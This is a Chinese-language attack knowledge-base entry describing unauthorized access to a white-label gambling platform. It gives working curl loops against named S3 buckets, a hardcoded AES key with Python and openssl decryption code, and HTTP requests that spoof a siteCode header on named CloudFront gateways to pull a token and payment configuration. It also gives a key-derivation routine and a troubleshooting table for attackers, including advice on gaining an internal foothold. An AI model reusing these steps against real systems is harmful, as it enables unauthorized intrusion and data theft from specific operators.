# 白标资金盘 S3 前端桶 /cocos/config_data.json 匿名可读 → 解出 siteCode 1387 新网关集群

## 定位与增量（重要：先看这里，避免与既有条目重复劳动）

本平台在 KB 里已有三块相邻积累，本条只记录它们的**缺口**：

| 既有条目 | 已覆盖 | 本条增量 |
|---|---|---|
| `wg-lobby-cocos-config-data-oss-bucket-unauth-aes-ecb-infra-l`（id 682） | config_data.json 匿名可读 + AES-128-ECB(`thanks,pig4cloud`) 解密；载体为**阿里云 OSS 桶 / nginx 反代**；实例 siteCode 101 / 1579 | 载体换成 **AWS S3 virtual-hosted 桶（*.s3.ap-east-1.amazonaws.com）**；新增租户 1387 / 971 / 025；且**做完了「解出 api_domain → 落地验证网关」**这一步（682 明确要求但当时未做） |
| `wg-lobby-1863-paytypesetting-unauth-signkey-disclosure`（id 1286） | 同端点 `payTypeSetting` 匿名可读，siteCode 1863，明文下发 **signKey** | siteCode **1387 是另一个集群**：`payTypeSetting` 匿名可读但**无 signKey**，NOPayList / payCategoryChannelList / payTypeV4 / payListV5 全部 41050 —— 记录该集群的**阴性边界**，避免后续在 1387 上重复找写面 |
| `wg-lobby-hall-member-getfastlogin-statictoken-is-session-sha`（id 1112）等 | staticToken 平台级共享语义 | 本条给出「匿名 getSysInfo 只凭 siteCode 头即返回 registermode / site_status / autoVisitorLogin / 风控指纹配置」的配置面判据 |

一句话：**这是「新载体 + 新租户集群 + 该集群阴性边界」的增量，技术原理与 682/1286 一致，不要重复手搓。**

## 适用面

rolldown/Vite 白标赌场·资金盘系（SPA 前端 + `/hall/api/**` 网关 + `siteCode` 租户化）。
同一套系统只改 `siteCode`、落地域名与桶；前端静态资源既可放阿里云 OSS（见 682），也可**直接放 AWS S3 桶**（本条）。
`/cocos/config_data.json` 是其公共前端配置，内容为 base64 密文。

## 前置条件

1. 前端桶对象为 public-read，`/cocos/config_data.json` 匿名 GET 返回 200。
2. 本机 `python3` + `pycryptodome`（或 `openssl`）。
3. **本机有系统代理时必须绕过**：`curl --noproxy '*'`，`requests(trust_env=False)`。
   否则会拿到代理页/超时，造成假 200 或假失败——这是这类目标最常见的误判来源。

## 复现步骤

### 1) 匿名取密文（零凭据）

```bash
for b in goxmoq-1387-yyy 1hvl7u-971 6j2oeq-025-ttt; do
  curl -s --noproxy '*' -o "cfg_${b}.b64" \
    -w "$b [%{http_code} %{size_download}]\n" \
    "https://${b}.s3.ap-east-1.amazonaws.com/cocos/config_data.json"
done
```

实测回显：

```
goxmoq-1387-yyy [200 3352]
1hvl7u-971     [200 3328]
6j2oeq-025-ttt [200 4268]
```

不带 Cookie、Authorization、`siteCode`、`token` 头。S3 侧可见 `Server: AmazonS3` / `x-amz-request-id`。

### 2) 解密：AES-128-ECB，前端硬编码常量

```bash
python3 - <<'EOF'
import base64, json
from Crypto.Cipher import AES

raw = open('cfg_goxmoq-1387-yyy.b64','rb').read()
pt  = AES.new(b'thanks,pig4cloud', AES.MODE_ECB).decrypt(base64.b64decode(raw.strip()))
pt  = pt.rstrip(b'\x01')          # 若为 PKCS7 则改用 unpad(pt, 16)
cfg = json.loads(pt)
print(cfg['siteCode'], cfg['api_domain'])
open('cfg_1387.plain.json','wb').write(pt)
EOF
```

等价 openssl：

```bash
openssl enc -d -aes-128-ecb -K $(printf 'thanks,pig4cloud' | xxd -p) \
  -base64 -A -in cfg_goxmoq-1387-yyy.b64
```

### 3) 明文判据

解密后为 4~7KB 合法 JSON，字段固定（节选）：

```json
{
  "siteCode": "1387",
  "api_domain": ["https://d1unp15hrp7ngf.cloudfront.net",
                 "https://d3iquihm61bpo6.cloudfront.net"],
  "lobby_domain": ["..."], "web_bucket_url": "...", "oss_url": "...",
  "download_domain": ["..."], "tg_domain": ["..."], "logReportUrl": "..."
}
```

本次三个租户解出结果：

| 桶 | siteCode | api_domain / 落点 | 备注 |
|---|---|---|---|
| goxmoq-1387-yyy | 1387 | d1unp15hrp7ngf / d3iquihm61bpo6 `.cloudfront.net` | 本轮主目标，公网可达 |
| 1hvl7u-971 | 971 | api-971.<租户域> | 与 025 同解析到 **内网 10.65.19.26**（内网拓扑外泄） |
| 6j2oeq-025-ttt | 025 | sawati-s3-025.<租户域> | 同上，内网 10.65.19.26 |

**判据**：匿名 200 + base64 + 能用固定密钥解出 `siteCode` 与 `api_domain[]` = 配置泄露成立。

### 4) 落地验证解出的网关（关键一步，别只交域名清单）

```http
GET /hall/api/gohal/getSysInfo?os_type=4 HTTP/1.1
Host: d1unp15hrp7ngf.cloudfront.net
siteCode: 1387
currency: CNY
User-Agent: <正常浏览器 UA>
```

实测：

```json
HTTP/2 200
{"code":1,"msg":"返回成功","version":"v2.12.0",
 "data":{"token":"<REDACTED>","registermode":3,"site_status":0,
         "autoVisitorLogin":1,"currency":"CNY", ...}}
```

- 不带 `siteCode` 头 → `41000`「Failed to obtain server」。
- 这说明**租户身份完全由客户端可控的头决定**：同一 CloudFront 主机可在任意"租户"身份下取配置。
- 泄露内容含公开 staticToken（平台级共享，前端 bundle 里也有）、`registermode=3`（注册模式）、`site_status`、`autoVisitorLogin` 以及风控/指纹相关配置。

### 5) 匿名读支付类型表（k1 信封）

```
k1 = md5(token + md5hex(token))[2:18]     # 16 位 hex = 16 字节 key
IV = 5421698523412578
AES-128-CBC + ZeroPadding，响应体 base64
```

```python
import base64, hashlib
from Crypto.Cipher import AES

def dec(body: str, token: str) -> str:
    k1 = hashlib.md5((token + hashlib.md5(token.encode()).hexdigest()).encode()).hexdigest()[2:18]
    return AES.new(k1.encode(), AES.MODE_CBC, b"5421698523412578")\
              .decrypt(base64.b64decode(body)).rstrip(b"\x00").decode()
```

```http
GET /hall/api/finance/pay/payTypeSetting HTTP/1.1
Host: d1unp15hrp7ngf.cloudfront.net
siteCode: 1387
currency: CNY
token: <上一步 getSysInfo 返回的 staticToken>
```

实测 200 / 5036B，解密得：

```json
{"code":1,"data":{"payTypeList":[
  {"payType":120090,"name":"银行卡/9"},
  {"payType":120091,"name":"支付宝"},
  {"payType":210083,"name":"虚拟币"},
  {"payType":540221,"name":"三方钱包"},
  {"payType":750917,"name":"提现转充值"}
  /* 共 18 条 */
]}}
```

**判据一句话**：匿名（无账号 / Cookie / session_key）拿到 base64 密文 → 固定 ECB 密钥解出 siteCode + api_domain → 仅凭 `siteCode` 头在解出的网关匿名取到 staticToken 与真实业务配置。三步闭环，说明这不是"文档泄露"，而是**可直接转化为攻击入口的配置泄露**。

## 本集群阴性边界（已实测，别重复投入）

siteCode=1387 这组网关（d1unp15hrp7ngf / d3iquihm61bpo6）上：

| 请求 | 回显 | 结论 |
|---|---|---|
| `payTypeSetting`（匿名） | 200，18 条 payTypeList，**无 signKey 字段** | 与 1863 集群不同（1863 明文下发 signKey） |
| `NOPayList` | `41050`「解析包异常」 | 通道清单面不通 |
| `payCategoryChannelList` / `payTypeV4` / `payListV5`（匿名） | `41050`「您的账号无权限」 | 支付配置深层面不通 |

因此本条止步于**配置 / 类型表级未授权泄露**，未取得资金写面，也未拿到可伪造的支付签名密钥。
跨租户通用性：1863 / 1579 同型缺陷已在 682、1286 中记录（各集群密钥与可读字段不同，需逐集群实测）。

## 失败排查表

| 现象 | 含义 | 处理 |
|---|---|---|
| 200 但返回 HTML / 带代理产品响应头 | 走了系统代理 | `--noproxy '*'`；核对 `Server` 是否为 `AmazonS3`、有无 `x-amz-request-id` |
| `403 AccessDenied` + `<Error><Code>AccessDenied` | 该桶对象非 public-read | 换同租户其它前端域 / OSS 桶；不要继续爆破桶名 |
| base64 解出乱码或填充错 | 通道混用 | 本条是 **ECB + 前端常量**；请求/响应通道才是 **CBC + k1 派生**，两者算法不同 |
| `41000` Failed to obtain server | 缺 `siteCode` 头 | 补 `siteCode:<租户号>` |
| `410099` 设备已登出 / 币种错误 | `currency` 不是该租户启用币种 | 1387 用 `CNY`；按解出的配置或前端 localStorage 选币种 |
| `404 openresty` / SPA 外壳 | 打到了纯静态前端而非网关 | 业务 API 在解出的 `api_domain`（本条为 `*.cloudfront.net`）上 |
| 解出的 api_domain 全内网（如 10.65.19.26） | 该租户只给了内网落点 | 说明需要同网段 foothold，别在外网耗时间 |

## 关联条目

- 682 `wg-lobby-cocos-config-data-oss-bucket-unauth-aes-ecb-infra-l` —— 同缺陷的 OSS / nginx 载体形态
- 1286 `wg-lobby-1863-paytypesetting-unauth-signkey-disclosure` —— 同端点 payTypeSetting，1863 集群**有** signKey
- 1112 `wg-lobby-hall-member-getfastlogin-statictoken-is-session-sha` —— staticToken 即会话密钥的利用侧
- 561 `sitecode3316-hall-finance-paytypev4-signkey-unauth` —— 匿名 signKey 的跨租户横向